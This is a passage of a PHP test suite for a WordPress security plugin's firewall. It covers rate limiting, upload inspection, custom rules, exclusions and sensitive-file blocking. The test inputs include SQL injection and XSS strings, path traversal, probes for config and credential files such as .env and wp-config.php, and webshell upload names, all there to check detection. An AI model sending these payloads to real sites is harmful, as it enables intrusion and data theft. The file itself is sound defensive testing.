check( 'Smith; Cat Supplies passes even without woo context', null === waf_get( 'Smith; Cat Supplies' ) );
check( 'cat print prose passes', null === waf_get( 'Sizes S, M; cat print available' ) );
check( 'hashtag prose passes', null === waf_get( "'Great plugin' #wordpress" ) );
check( 'search wp-config.php phrase passes', null === $waf->evaluate( waf_request( array(
	'uri' => '/?s=wp-config.php',
	'get' => array( 's' => 'wp-config.php' ),
) ) ) );
check( 'search union select tutorial passes', null === $waf->evaluate( waf_request( array(
	'uri' => '/?s=union+select+tutorial',
	'get' => array( 's' => 'union select tutorial' ),
) ) ) );
check( 'wp-config slug passes', null === $waf->evaluate( waf_request( array( 'uri' => '/blog/fix-wp-config-php-errors/' ) ) ) );
check( 'env tutorial prose passes', null === waf_get( 'How to use a .env file in WordPress' ) );

// Context tightening (audit B7).
check( 'wc-ajax on admin-ajax earns no billing relief', null !== $waf->evaluate( waf_request( array(
	'uri'    => '/wp-admin/admin-ajax.php?wc-ajax=checkout',
	'method' => 'POST',
	'get'    => array( 'wc-ajax' => 'checkout' ),
	'post'   => array( 'action' => 'some_plugin_action', 'billing_first_name' => '1 UNION SELECT password' ),
) ) ) );
check( 'uppercase wc-ajax action earns no relief', null !== $waf->evaluate( waf_request( array(
	'uri'    => '/?wc-ajax=CHECKOUT',
	'method' => 'POST',
	'get'    => array( 'wc-ajax' => 'CHECKOUT' ),
	'post'   => array( 'billing_first_name' => '1 UNION SELECT password' ),
) ) ) );
check( 'blog cart segment earns no relief', null !== $waf->evaluate( waf_request( array(
	'uri'    => '/blog/cart/',
	'method' => 'POST',
	'post'   => array( 'billing_first_name' => '1 UNION SELECT password' ),
) ) ) );
check( 'rest_route traversal earns no relief', null !== $waf->evaluate( waf_request( array(
	'uri'    => '/?rest_route=/wc/../wp/v2/users',
	'method' => 'POST',
	'get'    => array( 'rest_route' => '/wc/../wp/v2/users' ),
	'post'   => array( 'billing_first_name' => '1 UNION SELECT password' ),
) ) ) );
check( 'genuine checkout billing SQLi relief is field-scoped (documented trade-off)', null === $waf->evaluate( waf_request( array(
	'uri'    => '/?wc-ajax=checkout',
	'method' => 'POST',
	'get'    => array( 'wc-ajax' => 'checkout' ),
	'post'   => array( 'billing_first_name' => "O'Brien" ),
) ) ) );
check( 'deep nesting depth 6 scanned', null !== $waf->evaluate( waf_request( array(
	'method' => 'POST',
	'post'   => array( 'x' => array( 'a' => array( 'b' => array( 'c' => array( 'd' => array( 'e' => '<script>x</script>' ) ) ) ) ) ),
) ) ) );



// --- v2.2.1 Batch A ---------------------------------------------------------
use ABSecurityShield\WafRateLimit;

function waf_set_raw( $key, $value ) {
	$raw         = get_option( 'abss_settings', array() );
	$raw         = is_array( $raw ) ? $raw : array();
	$raw[ $key ] = $value;
	update_option( 'abss_settings', $raw );
}
function waf_unset_raw( $key ) {
	$raw = get_option( 'abss_settings', array() );
	unset( $raw[ $key ] );
	update_option( 'abss_settings', $raw );
}

// Method validation.
foreach ( array( 'GET', 'POST', 'HEAD', 'PUT', 'PATCH', 'DELETE', 'OPTIONS' ) as $method ) {
	check( "method {$method} allowed", null === $waf->evaluate( waf_request( array( 'method' => $method ) ) ) );
}
foreach ( array( 'TRACE', 'CONNECT', 'PROPFIND', 'BREW' ) as $method ) {
	$hit = $waf->evaluate( waf_request( array( 'method' => $method ) ) );
	check( "method {$method} flagged", null !== $hit && 'waf_invalid_method' === $hit['rule'] );
}

// Endpoint policies: strict endpoints get no field relief.
check( 'strict: login endpoint group', 'login' === Waf::endpoint_group( '/wp-login.php' ) );
check( 'strict: xmlrpc endpoint group', 'xmlrpc' === Waf::endpoint_group( '/xmlrpc.php' ) );
check( 'strict: rest auth route strict', Waf::is_strict_endpoint( '/wp-json/wp/v2/application-passwords', waf_request( array( 'uri' => '/wp-json/wp/v2/application-passwords' ) ) ) );
check( 'strict: ordinary rest route not strict', ! Waf::is_strict_endpoint( '/wp-json/wp/v2/posts', waf_request( array( 'uri' => '/wp-json/wp/v2/posts' ) ) ) );
check(
	'strict: search relief does not apply on wp-login.php',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/wp-login.php?s=union+select+tutorial',
		'get' => array( 's' => 'union select tutorial' ),
	) ) )
);
check(
	'strict: checkout-field relief does not apply on wp-admin',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/admin-post.php',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => "1' OR 1=1 -- " ),
	) ) )
);
check(
	'strict: content relief does not apply on REST auth route',
	null !== $waf->evaluate( waf_request( array(
		'uri'            => '/wp-json/wp/v2/application-passwords',
		'method'         => 'POST',
		'logged_in'      => true,
		'can_edit_posts' => true,
		'post'           => array( 'content' => '<script>alert(1)</script>' ),
	) ) )
);
check(
	'strict: password field still never scanned on login',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-login.php',
		'method' => 'POST',
		'post'   => array( 'log' => 'admin', 'pwd' => '1 UNION SELECT <script>' ),
	) ) )
);

// Oversized bodies.
$big_body = str_repeat( 'a', 70000 );
$hit      = $waf->evaluate( waf_request( array(
	'uri'          => '/wp-json/wp/v2/posts',
	'method'       => 'POST',
	'raw_body'     => $big_body,
	'content_type' => 'application/json',
) ) );
check( 'oversized body produces waf_oversized hit', null !== $hit && 'waf_oversized' === $hit['rule'] );
check( 'oversized outside strict auth is monitor-action', null !== $hit && 'monitor' === $hit['action'] );
$hit = $waf->evaluate( waf_request( array(
	'uri'            => '/wp-login.php',
	'method'         => 'POST',
	'raw_body'       => $big_body,
	'content_type'   => 'application/x-www-form-urlencoded',
	'content_length' => 70000,
) ) );
check( 'oversized login body is block-action', null !== $hit && 'waf_oversized' === $hit['rule'] && 'block' === $hit['action'] );
check(
	'oversized multipart upload not flagged for size',
	null === $waf->evaluate( waf_request( array(
		'uri'            => '/wp-admin/async-upload.php',
		'method'         => 'POST',
		'content_type'   => 'multipart/form-data; boundary=x',
		'content_length' => 5000000,
	) ) )
);
waf_set_raw( 'waf_max_body_kb', 128 );
check( 'waf_max_body_kb honoured', 128 * 1024 === Waf::max_body_bytes() );
check(
	'body under raised limit not oversized',
	null === $waf->evaluate( waf_request( array(
		'uri'          => '/wp-json/wp/v2/posts',
		'method'       => 'POST',
		'raw_body'     => '{"title":"hello"}',
		'content_type' => 'application/json',
	) ) )
);
waf_set_raw( 'waf_max_body_kb', 99999 );
check( 'waf_max_body_kb clamped to 1024', 1024 * 1024 === Waf::max_body_bytes() );
waf_unset_raw( 'waf_max_body_kb' );

// Sensitive files.
foreach ( array( '/wp-config.php', '/.env', '/.git/config', '/.git/refs/heads/main', '/wp-content/debug.log', '/backup.sql' ) as $path ) {
	$hit = $waf->evaluate( waf_request( array( 'uri' => $path ) ) );
	check( "sensitive file {$path} flagged", null !== $hit && 'sensitive_file_access' === $hit['rule'] );
}
check( 'wp-config blog slug still passes', null === $waf->evaluate( waf_request( array( 'uri' => '/blog/fix-wp-config-php-errors/' ) ) ) );

// Upload inspection.
check( 'upload shell.php flagged', 'waf_upload_executable' === Waf::upload_filename_hit( 'shell.php' )['rule'] );
check( 'upload double extension flagged', 'waf_upload_double_extension' === Waf::upload_filename_hit( 'shell.php.jpg' )['rule'] );
check( 'upload .htaccess flagged', null !== Waf::upload_filename_hit( '.htaccess' ) );
check( 'upload photo.jpg passes', null === Waf::upload_filename_hit( 'photo.jpg' ) );
check( 'upload archive.tar.gz passes', null === Waf::upload_filename_hit( 'archive.tar.gz' ) );
check( 'upload my.photo.2024.jpg passes', null === Waf::upload_filename_hit( 'my.photo.2024.jpg' ) );
check(
	'upload filename in request flagged',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/async-upload.php',
		'method' => 'POST',
		'files'  => array( 'evil.php' ),
	) ) )
);

$GLOBALS['abss_test_can'] = false;
Settings::update( array( 'waf_mode' => 'monitor' ) );
$file   = array( 'name' => 'shell.php', 'type' => 'application/x-php', 'tmp_name' => '', 'error' => 0, 'size' => 10 );
$result = $waf->inspect_upload( $file );
check( 'upload monitor mode logs but allows', empty( $result['error'] ) );
Settings::update( array( 'waf_mode' => 'block' ) );
$result = $waf->inspect_upload( $file );
check( 'upload block mode rejects php', ! empty( $result['error'] ) );
$file   = array( 'name' => 'photo.jpg', 'type' => 'text/html', 'tmp_name' => '', 'error' => 0, 'size' => 10 );
$result = $waf->inspect_upload( $file );
check( 'upload MIME mismatch rejected in block mode', ! empty( $result['error'] ) );
$file   = array( 'name' => 'photo.jpg', 'type' => 'image/jpeg', 'tmp_name' => '', 'error' => 0, 'size' => 10 );
$result = $waf->inspect_upload( $file );
check( 'upload clean image passes in block mode', empty( $result['error'] ) );
$GLOBALS['abss_test_can'] = true;
$file   = array( 'name' => 'shell.php', 'type' => 'application/x-php', 'tmp_name' => '', 'error' => 0, 'size' => 10 );
$result = $waf->inspect_upload( $file );
check( 'upload admin exempt by default', empty( $result['error'] ) );
Settings::update( array( 'waf_inspect_admins' => true ) );
$result = $waf->inspect_upload( $file );
check( 'upload admin inspected when waf_inspect_admins on', ! empty( $result['error'] ) );
Settings::update( array( 'waf_inspect_admins' => false, 'waf_mode' => 'monitor' ) );

// Custom rules.
check( 'custom rule valid', true === Waf::validate_custom_rule( array( 'pattern' => 'evilbot', 'action' => 'block', 'label' => 'bot' ) ) );
check( 'custom rule invalid regex rejected', true !== Waf::validate_custom_rule( array( 'pattern' => '([a-z', 'action' => 'block' ) ) );
check( 'custom rule catastrophic rejected', true !== Waf::validate_custom_rule( array( 'pattern' => '(a+)+$', 'action' => 'block' ) ) );
check( 'custom rule catastrophic .* rejected', true !== Waf::validate_custom_rule( array( 'pattern' => '(.*)*x', 'action' => 'block' ) ) );
check( 'custom rule too long rejected', true !== Waf::validate_custom_rule( array( 'pattern' => str_repeat( 'a', 201 ), 'action' => 'block' ) ) );
check( 'custom rule bad action rejected', true !== Waf::validate_custom_rule( array( 'pattern' => 'x', 'action' => 'destroy' ) ) );
check( 'custom rule backreference rejected', true !== Waf::validate_custom_rule( array( 'pattern' => '(a)\\1', 'action' => 'block' ) ) );
waf_set_raw( 'waf_custom_rules', array(
	array( 'pattern' => 'evilbot', 'action' => 'block', 'label' => 'Evil bot' ),
	array( 'pattern' => '(a+)+$', 'action' => 'block', 'label' => 'bad' ),
) );
$hit = waf_get( 'hello evilbot world' );
check( 'custom rule matches with block action', null !== $hit && 'custom_1' === $hit['rule'] && 'block' === $hit['action'] );
check( 'custom rule clean value passes', null === waf_get( 'hello world' ) );
waf_unset_raw( 'waf_custom_rules' );
// Regex CPU guard: a pattern that passes the nested-quantifier
// heuristic but backtracks heavily must still finish quickly
// (bounded text + lowered pcre.backtrack_limit in matching),
// must not match, and must restore the backtrack limit.
waf_set_raw( 'waf_custom_rules', array( array( 'pattern' => 'a*a*a*a*a*a*b', 'action' => 'block', 'label' => 'slow' ) ) );
$abss_before_limit = ini_get( 'pcre.backtrack_limit' );
$abss_t0           = microtime( true );
$abss_slow_hit     = waf_get( str_repeat( 'a', 4000 ) . 'c' );
$abss_elapsed      = microtime( true ) - $abss_t0;
check( 'regex CPU guard: heavy-backtrack rule finishes fast', $abss_elapsed < 2.0 );
check( 'regex CPU guard: heavy-backtrack rule does not false-match', null === $abss_slow_hit || 'custom_1' !== $abss_slow_hit['rule'] );
check( 'regex CPU guard: backtrack limit restored', ini_get( 'pcre.backtrack_limit' ) === $abss_before_limit );
waf_unset_raw( 'waf_custom_rules' );

// Rate limiting.
$web_context = array( 'sapi' => 'fpm-fcgi', 'wp_cli' => false, 'remote_addr' => '203.0.113.10' );
$limiter     = new WafRateLimit( static function () { return 1700000000; }, $web_context );
check( 'rate limit login default 30', 30 === $limiter->limit_for_group( 'login' ) );
check( 'rate limit general off by default', 0 === $limiter->limit_for_group( 'general' ) );
$last = null;
for ( $i = 0; $i < 31; $i++ ) {
	$last = $limiter->check( '198.51.100.9', 'login' );
}
check( 'rate limit triggers after limit', false === $last['allowed'] && 31 === $last['count'] && $last['retry_after'] > 0 );
check( 'rate limit other IP unaffected', true === $limiter->check( '198.51.100.10', 'login' )['allowed'] );
Settings::update( array( 'login_allowlist' => array( '198.51.100.11' ) ) );
for ( $i = 0; $i < 35; $i++ ) {
	$last = $limiter->check( '198.51.100.11', 'login' );
}
check( 'rate limit allowlisted IP exempt', true === $last['allowed'] && true === $last['exempt'] );
Settings::update( array( 'login_allowlist' => array() ) );
waf_set_raw( 'waf_rate_limit_per_minute', 5 );
check( 'rate limit configured applies to general', 5 === $limiter->limit_for_group( 'general' ) );
waf_set_raw( 'waf_rate_limit_enabled', false );
check( 'rate limit can be disabled', 0 === $limiter->limit_for_group( 'login' ) );
waf_unset_raw( 'waf_rate_limit_per_minute' );
waf_unset_raw( 'waf_rate_limit_enabled' );

// Local recovery is never rate limited (QA issue 3): CLI for
// every group, loopback HTTP for general only, and forwarded
// headers can never grant loopback.
$cli_limiter = new WafRateLimit(
	static function () { return 1700000000; },
	array( 'sapi' => 'cli', 'wp_cli' => false, 'remote_addr' => '' )
);
$last = null;
for ( $i = 0; $i < 5; $i++ ) {
	$last = $cli_limiter->check( '198.51.100.21', 'login', 2 );
}
check( 'rate limit CLI SAPI exempt even for login', true === $last['allowed'] && true === $last['exempt'] && 0 === $last['count'] );
$wp_cli_limiter = new WafRateLimit(
	static function () { return 1700000000; },
	array( 'sapi' => 'fpm-fcgi', 'wp_cli' => true, 'remote_addr' => '203.0.113.10' )
);
check( 'rate limit WP_CLI constant exempt', true === $wp_cli_limiter->check( '198.51.100.22', 'general', 1 )['exempt'] );
$loopback_limiter = new WafRateLimit(
	static function () { return 1700000000; },
	array( 'sapi' => 'fpm-fcgi', 'wp_cli' => false, 'remote_addr' => '127.0.0.1' )
);
$last = null;
for ( $i = 0; $i < 5; $i++ ) {
	$last = $loopback_limiter->check( '127.0.0.1', 'general', 2 );
}
check( 'rate limit loopback exempt for general', true === $last['allowed'] && true === $last['exempt'] && 0 === $last['count'] );
$last = null;
for ( $i = 0; $i < 3; $i++ ) {
	$last = $loopback_limiter->check( '127.0.0.1', 'login', 2 );
}
check( 'rate limit loopback still counted for login', false === $last['allowed'] && false === $last['exempt'] );
// Spoofed X-Forwarded-For: resolved IP claims loopback but
// the direct connection (REMOTE_ADDR) is remote.
$spoof_limiter = new WafRateLimit(
	static function () { return 1700000000; },
	array( 'sapi' => 'fpm-fcgi', 'wp_cli' => false, 'remote_addr' => '198.51.100.23' )
);
$last = null;
for ( $i = 0; $i < 3; $i++ ) {
	$last = $spoof_limiter->check( '127.0.0.1', 'general', 2 );
}
check( 'rate limit spoofed loopback header not exempt', false === $last['allowed'] && false === $last['exempt'] );
// Local reverse proxy forwarding a real visitor: REMOTE_ADDR
// is loopback but the resolved visitor IP is public.
$last = null;
for ( $i = 0; $i < 3; $i++ ) {
	$last = $loopback_limiter->check( '198.51.100.24', 'general', 2 );
}
check( 'rate limit proxied public visitor not exempt', false === $last['allowed'] && false === $last['exempt'] );
$cli_server_limiter = new WafRateLimit(
	static function () { return 1700000000; },
	array( 'sapi' => 'cli-server', 'wp_cli' => false, 'remote_addr' => '198.51.100.25' )
);
check( 'rate limit cli-server SAPI not exempt', false === $cli_server_limiter->check( '198.51.100.25', 'general', 1 )['exempt'] );

// Same exemption through inspect() with a low general limit:
// loopback and CLI pass repeatedly, a remote visitor hits.
waf_set_raw( 'waf_rate_limit_per_minute', 1 );
$loopback_request = waf_request( array( 'ip' => '127.0.0.1', 'remote_addr' => '127.0.0.1' ) );
check(
	'inspect loopback general never rate limited',
	null === $waf->inspect( $loopback_request ) && null === $waf->inspect( $loopback_request )
);
$cli_request = waf_request( array( 'ip' => '198.51.100.26', 'remote_addr' => '', 'sapi' => 'cli' ) );
check(
	'inspect CLI never rate limited',
	null === $waf->inspect( $cli_request ) && null === $waf->inspect( $cli_request )
);
$remote_request = waf_request( array( 'ip' => '198.51.100.27', 'remote_addr' => '198.51.100.27' ) );
$waf->inspect( $remote_request );
$hit = $waf->inspect( $remote_request );
check( 'inspect remote general still rate limited', null !== $hit && 'waf_rate_limit' === $hit['rule'] );
waf_unset_raw( 'waf_rate_limit_per_minute' );

// Learning mode + exclusions.
delete_option( Waf::LEARNING_OPTION );
waf_set_raw( 'waf_mode', 'learning' );
check( 'learning mode recognised', 'learning' === $waf->mode() );
$hit = $waf->inspect( waf_request( array( 'uri' => '/search/', 'get' => array( 'q' => '<script>x</script>' ) ) ) );
check( 'learning mode allows request', null !== $hit );
$entries = Waf::learning_entries();
check( 'learning entry recorded with param', 1 === count( $entries ) && 'q' === $entries[0]['param'] && '/search/' === $entries[0]['path'] );
$waf->inspect( waf_request( array( 'uri' => '/search/', 'get' => array( 'q' => '<script>y</script>' ) ) ) );
$entries = Waf::learning_entries();
check( 'learning entry count increments', 1 === count( $entries ) && 2 === $entries[0]['count'] );
check( 'exclusion added by admin', Waf::add_exclusion( array( 'path' => '/search/', 'param' => 'q', 'rule' => 'xss_script_tag' ) ) );
check(
	'exclusion honoured',
	null === $waf->evaluate( waf_request( array( 'uri' => '/search/', 'get' => array( 'q' => '<script>x</script>' ) ) ) )
);
check(
	'exclusion does not cover other params',
	null !== $waf->evaluate( waf_request( array( 'uri' => '/search/', 'get' => array( 'other' => '<script>x</script>' ) ) ) )
);
// Narrow exclusion must also work for GET, where the payload
// is in the query string (QA issue 2): the URI-level scan
// used to hit with param '' before the GET scan could apply
// the path+param+rule exclusion, unlike POST.
check(
	'GET exclusion honoured for exact path+param+rule',
	null === $waf->evaluate( waf_request( array(
		'uri' => '/search/?q=%3Cscript%3Ex%3C%2Fscript%3E',
		'get' => array( 'q' => '<script>x</script>' ),
	) ) )
);
check(
	'GET exclusion honoured for array param',
	null === $waf->evaluate( waf_request( array(
		'uri' => '/search/?q%5B%5D=%3Cscript%3Ex%3C%2Fscript%3E',
		'get' => array( 'q' => array( '<script>x</script>' ) ),
	) ) )
);
$hit = $waf->evaluate( waf_request( array(
	'uri' => '/search/?q=%3Cscript%3Ex%3C%2Fscript%3E&other=%3Cscript%3Ey%3C%2Fscript%3E',
	'get' => array( 'q' => '<script>x</script>', 'other' => '<script>y</script>' ),
) ) );
check( 'GET exclusion does not cover neighbouring param', null !== $hit && 'xss_script_tag' === $hit['rule'] );
$hit = $waf->evaluate( waf_request( array(
	'uri' => '/search/?q=javascript%3Aalert(1)',
	'get' => array( 'q' => 'javascript:alert(1)' ),
) ) );
check( 'GET exclusion does not cover neighbouring rule', null !== $hit && 'xss_javascript_uri' === $hit['rule'] );
$hit = $waf->evaluate( waf_request( array(
	'uri' => '/search/?q=%3Cscript%3Ex%3C%2Fscript%3E+javascript%3Aalert(1)',
	'get' => array( 'q' => '<script>x</script> javascript:alert(1)' ),
) ) );
check(
	'GET exclusion does not hide second rule in same param',
	null !== $hit && 'xss_javascript_uri' === $hit['rule'] && 'q' === $hit['param']
);
$hit = $waf->evaluate( waf_request( array(
	'uri' => '/other/?q=%3Cscript%3Ex%3C%2Fscript%3E',
	'get' => array( 'q' => '<script>x</script>' ),
) ) );
check( 'GET exclusion does not cover neighbouring path', null !== $hit && 'xss_script_tag' === $hit['rule'] );
$hit = $waf->evaluate( waf_request( array(
	'uri' => '/search/?q=%3Cscript%3Ex%3C%2Fscript%3E&q=clean',
	'get' => array( 'q' => 'clean' ),
) ) );
check( 'GET exclusion does not hide duplicate-param pollution', null !== $hit && 'waf_param_pollution' === $hit['rule'] );
$hit = $waf->evaluate( waf_request( array(
	'uri'    => '/search/?q=%3Cscript%3Ex%3C%2Fscript%3E',
	'method' => 'POST',
	'get'    => array( 'q' => '<script>x</script>' ),
	'post'   => array( 'other' => '<script>y</script>' ),
) ) );
check( 'GET exclusion does not cover POST body attack', null !== $hit && 'post' === $hit['source'] );
check( 'all-empty exclusion rejected', null === Waf::sanitize_exclusion( array() ) );
$GLOBALS['abss_test_can'] = false;
check( 'exclusion add requires manage_options', false === Waf::add_exclusion( array( 'path' => '/x/' ) ) );
$GLOBALS['abss_test_can'] = true;
check( 'exclusion removed', Waf::remove_exclusion( 0 ) && array() === Waf::exclusions() );
check( 'learning entries cleared', Waf::clear_learning_entries() && array() === Waf::learning_entries() );
Settings::update( array( 'waf_mode' => 'monitor' ) );



// Block-mode enforcement decisions.
Settings::update( array( 'waf_mode' => 'block' ) );
$hit = $waf->inspect( waf_request( array(
	'uri'          => '/wp-json/wp/v2/posts',
	'method'       => 'POST',
	'raw_body'     => str_repeat( 'a', 70000 ),
	'content_type' => 'application/json',
) ) );
check( 'oversized general body does not block in block mode', null !== $hit && 'waf_oversized' === $hit['rule'] );
waf_set_raw( 'waf_custom_rules', array( array( 'pattern' => 'evilbot', 'action' => 'monitor', 'label' => 'bot' ) ) );
$hit = $waf->inspect( waf_request( array( 'get' => array( 'q' => 'evilbot' ) ) ) );
check( 'monitor-action custom rule does not block in block mode', null !== $hit && 'custom_1' === $hit['rule'] );
waf_unset_raw( 'waf_custom_rules' );
waf_set_raw( 'waf_rate_limit_per_minute', 2 );
$login_post = waf_request( array(
	'uri'    => '/wp-login.php',
	'method' => 'POST',
	'ip'     => '198.51.100.99',
	'post'   => array( 'log' => 'someone' ),
) );
$waf->inspect( $login_post );
$waf->inspect( $login_post );
$rate_blocked = false;
try {
	$waf->inspect( $login_post );
} catch ( ABSS_Test_WP_Die $e ) {
	$rate_blocked = true;
}
check( 'rate limit blocks with 429 die in block mode', $rate_blocked );
waf_unset_raw( 'waf_rate_limit_per_minute' );
Settings::update( array( 'waf_mode' => 'monitor' ) );


echo $failures ? "\n{$failures} failure(s)\n" : "\nAll WAF tests passed.\n";
exit( $failures ? 1 : 0 );
